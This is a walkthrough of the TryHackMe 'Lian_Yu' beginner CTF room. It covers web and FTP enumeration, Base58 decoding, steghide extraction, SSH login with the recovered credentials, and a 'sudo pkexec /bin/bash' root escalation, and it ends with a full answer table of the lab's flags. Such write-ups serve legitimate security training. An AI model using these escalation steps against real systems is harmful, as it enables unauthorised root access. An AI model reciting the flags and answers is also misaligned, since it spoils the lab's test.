# Lian_Yu

![102 Lian_Yu](../assets/lianyu.jpg)

- **Room:** https://tryhackme.com/room/lianyu
- **Difficulty:** Easy
- **Duration:** 45 min
- **Type:** CTF — Arrowverse-themed beginner Linux machine, user and root flags
- **Creator:** Not stated
- **Official description:** "Welcome to Lian_YU, this Arrowverse themed beginner CTF box! Capture the flags and have fun."

## Learning objectives

- Enumerate services and web directories recursively, including non-standard file extensions hinted at in page source.
- Spot credentials hidden in white-on-white text and HTML comments.
- Recognise and decode Base58-encoded strings.
- Use recovered credentials against FTP and analyse downloaded files.
- Extract data hidden in images with steghide/stegseek.
- Repair a deliberately corrupted PNG header (magic bytes) to view the image.
- Correlate clues across files to identify the correct SSH username and password.
- Enumerate sudo permissions and abuse an unrestricted `pkexec` rule for privilege escalation.

## Tools used

OpenVPN (or AttackBox), Nmap, Gobuster/dirb/ffuf/feroxbuster for directory and extension enumeration, a Base58 decoder (e.g. CyberChef), FTP client, steghide/stegseek with rockyou.txt, a hex editor (e.g. hexedit) and exiftool/file for image inspection, SSH, and standard Linux commands (`ls -la`, `cat`, `sudo -l`, `id`, `whoami`).

## Diagrams

### The attack chain — island clues to root

```mermaid
flowchart LR
    A[Nmap<br/>21 FTP / 22 SSH / 80 HTTP / 111 RPC] --> B[Gobuster<br/>/island]
    B --> C[White text code word<br/>vigilante]
    B --> D[Gobuster /island<br/>/island/2100]
    D --> E[HTML comment<br/>.ticket extension]
    E --> F[green_arrow.ticket<br/>Base58 RTy8yhBQdscX]
    F --> G[FTP vigilante<br/>!#th3h00d]
    G --> H[Images<br/>aa.jpg / Leave_me_alone.png / Queen's_Gambit.png]
    H --> I[steghide aa.jpg<br/>passphrase password -> ss.zip]
    I --> J[shado<br/>M3tahuman]
    J --> K[SSH slade<br/>user.txt]
    K --> L[sudo -l<br/>pkexec]
    L --> M[sudo pkexec /bin/bash<br/>root.txt]
```

*Diagram: each clue unlocks the next service — web enumeration yields FTP credentials, FTP yields images, and the images yield SSH credentials. Diagram created for this writeup.*

### Correlating the clues

```mermaid
flowchart TD
    A[Web clues] --> B[vigilante = FTP username]
    A --> C[.ticket -> green_arrow.ticket<br/>Base58 -> FTP password]
    D[FTP images] --> E[aa.jpg steghide<br/>ss.zip -> shado -> M3tahuman]
    D --> F[Leave_me_alone.png<br/>fix PNG magic bytes<br/>confirms password hint]
    D --> G[Other-user hint<br/>slade = SSH username]
    E --> H[SSH slade / M3tahuman]
    F --> H
    G --> H
    H --> I[sudo pkexec -> root]
```

*Diagram: no single file gives a full login — the username, password, and confirmation come from three different places. Diagram created for this writeup.*

## Methodology

Replace `<TARGET_IP>` with the deployed machine IP. Only scan targets you are authorised to test.

### 1. Deploy and enumerate services

```bash
nmap -sC -sV -Pn <TARGET_IP>
```

Typical results: 21 FTP (vsftpd 3.0.2, anonymous login denied), 22 SSH (OpenSSH), 80 HTTP (Apache, title "Purgatory"), and 111 RPC/rpcbind (plus a high RPC status port) — the RPC services are not part of the intended path.

**Answer — deploy the VM and start the enumeration: No answer needed.**

### 2. Web enumeration — /island and the code word

```bash
gobuster dir -u http://<TARGET_IP> -w /usr/share/wordlists/dirb/big.txt
# /island
curl -s http://<TARGET_IP>/island/
```

The `/island/` page hides a code word in white text on a white background — select all text or view the page source to reveal it: `vigilante`. Keep it; it becomes the FTP username.

Enumerate beneath `/island`:

```bash
gobuster dir -u http://<TARGET_IP>/island -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt
# /island/2100
```

**Answer — web directory found: `2100`.**

### 3. The .ticket file — extension fuzzing from an HTML comment

The `/island/2100/` page source contains an HTML comment hinting you can avail your `.ticket` there. That non-standard extension will never be found by default wordlists, so add it explicitly:

```bash
gobuster dir -u http://<TARGET_IP>/island/2100 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt -x ticket
# /island/2100/green_arrow.ticket
curl -s http://<TARGET_IP>/island/2100/green_arrow.ticket
# RTy8yhBQdscX
```

**Answer — file name found: `green_arrow.ticket`.**

### 4. Base58 decode — the FTP password

`RTy8yhBQdscX` is not hex or Base64; it decodes as Base58 (the Bitcoin-style alphabet that omits `0`, `O`, `I`, and `l`). Decoding it — for example with CyberChef's "From Base58" — gives:

```text
!#th3h00d
```

**Answer — FTP password: `!#th3h00d`.**

Combined with the code word, the FTP login is `vigilante` / `!#th3h00d`.

### 5. FTP — download the images

```bash
ftp <TARGET_IP>
# Name: vigilante
# Password: !#th3h00d
ftp> ls -la
ftp> mget *
ftp> bye
```

The interesting downloads are three images — `aa.jpg`, `Leave_me_alone.png`, and `Queen's_Gambit.png` — along with hint files in some listings that point to a second user, `slade`, who will matter for SSH. `Queen's_Gambit.png` is a decoy with no extractable payload on the intended path.

### 6. Steganography — aa.jpg hides ss.zip

`Leave_me_alone.png` will not open: its PNG signature has been deliberately corrupted. Inspect and repair the magic bytes:

```bash
file Leave_me_alone.png
exiftool Leave_me_alone.png
# Error: File format error
hexedit Leave_me_alone.png
# Corrupt: 58 45 6F AE 0A 0D 1A 0A
# Correct: 89 50 4E 47 0D 0A 1A 0A  (.PNG)
```

Once the first bytes are restored to `89 50 4E 47 0D 0A 1A 0A`, the image opens and shows a message ending in the word `password` — the steghide passphrase for `aa.jpg` (stegseek with rockyou.txt finds the same passphrase):

```bash
steghide extract -sf aa.jpg
# Enter passphrase: password
# wrote extracted data to "ss.zip"
unzip ss.zip
# passwd.txt  shado
cat passwd.txt
cat shado
# M3tahuman
```

`passwd.txt` is flavour text; `shado` contains the SSH password `M3tahuman`.

**Answer — file name with SSH password: `shado`.**

### 7. SSH as slade — the user flag

The SSH username is `slade` (from the FTP hint files / Arrowverse context), not `vigilante`:

```bash
ssh slade@<TARGET_IP>
# password: M3tahuman
cat ~/user.txt
```

**Answer — user flag: `THM{P30P7E_K33P_53CRET5__C0MPUT3R5_D0N'T}` — Verify in lab** (single-source candidate; confirm with `cat ~/user.txt` on your instance, preserving the double underscore and apostrophe exactly).

### 8. sudo pkexec to root

Check what `slade` may run with sudo:

```bash
sudo -l
# User slade may run the following commands on LianYu:
#     (root) PASSWD: /usr/bin/pkexec
```

`pkexec` runs a program as another user; granted via sudoers with no restriction on which program it may execute, it is a direct route to a root shell. The `PASSWD` tag means slade's own password (`M3tahuman`) is required:

```bash
sudo pkexec /bin/bash
# password: M3tahuman
whoami
# root
cat /root/root.txt
```

**Answer — root flag: `THM{MY_W0RD_I5_MY_B0ND_IF_I_ACC3PT_YOUR_CONTRACT_THEN_IT_WILL_BE_COMPL3TED_OR_I'LL_BE_D34D}`.**

## All Questions & Answers

| Task | Question | Answer |
|------|----------|--------|
| 1 | Deploy the VM and Start the Enumeration. | No answer needed |
| 1 | What is the Web Directory you found? | `2100` |
| 1 | what is the file name you found? | `green_arrow.ticket` |
| 1 | what is the FTP Password? | `!#th3h00d` |
| 1 | what is the file name with SSH password? | `shado` |
| 1 | user.txt | `THM{P30P7E_K33P_53CRET5__C0MPUT3R5_D0N'T}` — Verify in lab |
| 1 | root.txt | `THM{MY_W0RD_I5_MY_B0ND_IF_I_ACC3PT_YOUR_CONTRACT_THEN_IT_WILL_BE_COMPL3TED_OR_I'LL_BE_D34D}` |

Note: 7 entries (1 task) — 1 no-answer prompt and 6 scored answers. Verification: slug `lianyu`, Easy, 45 min verified against Bharat's completed-list card, overriding secondary listings that call the room Medium; creator not stated. The chain `vigilante` → `/island/2100/green_arrow.ticket` → Base58 `RTy8yhBQdscX` → `!#th3h00d` → FTP images → steghide `aa.jpg` (passphrase `password`) → `ss.zip` → `shado` (`M3tahuman`) → SSH `slade` → `sudo pkexec /bin/bash` agrees across public walkthroughs. Caveats: the user flag above is a single-source candidate, so it is marked Verify in lab — confirm it with `cat ~/user.txt`, keeping the double underscore and apostrophe; the root flag is as researched across walkthroughs. FTP directory listings vary slightly between walkthroughs (extra hint/README/username files appear in some), but the three images and the `slade` hint are consistent; `Queen's_Gambit.png` and the RPC ports are decoys. The corrupted PNG header (`58 45 6F AE...` instead of `89 50 4E 47...`) and the `password` passphrase are consistent across sources; some walkthroughs extract `aa.jpg` with an empty passphrase prompt flow or stegseek/rockyou instead — the extracted `ss.zip` and `shado` contents are the same.

## Key takeaways

- **Read the source, not just the page.** The FTP username was white-on-white text and the `.ticket` extension was an HTML comment — both invisible in a normal browser view.
- **Let hints shape your wordlists.** No default directory list contains `.ticket`; adding the hinted extension was the key enumeration step.
- **Recognise encodings by alphabet.** Base58's missing `0`/`O`/`I`/`l` characters distinguish it from Base64, and decoding is not decryption.
- **Credentials are split across services.** Web clues unlocked FTP, FTP files unlocked SSH — correlate usernames and passwords separately instead of expecting one file to give both.
- **Check file signatures.** A corrupted PNG header is a one-minute hexedit fix once you compare against the real magic bytes.
- **Weak steghide passphrases fall fast.** `password` is in every wordlist; steganography with a guessable passphrase is obfuscation, not protection.
- **Unrestricted `pkexec` in sudoers is root.** Any sudo rule that lets a user run a program-launcher as root without restricting its arguments is effectively a root shell.
- **Defensive fixes:** never embed credentials or hints in HTML, disable FTP or enforce strong unique passwords, keep credential-bearing files off network shares, use strong passphrases for embedded data, and restrict sudo rules to specific commands that cannot spawn shells.

## Sources

- Official room: https://tryhackme.com/room/lianyu
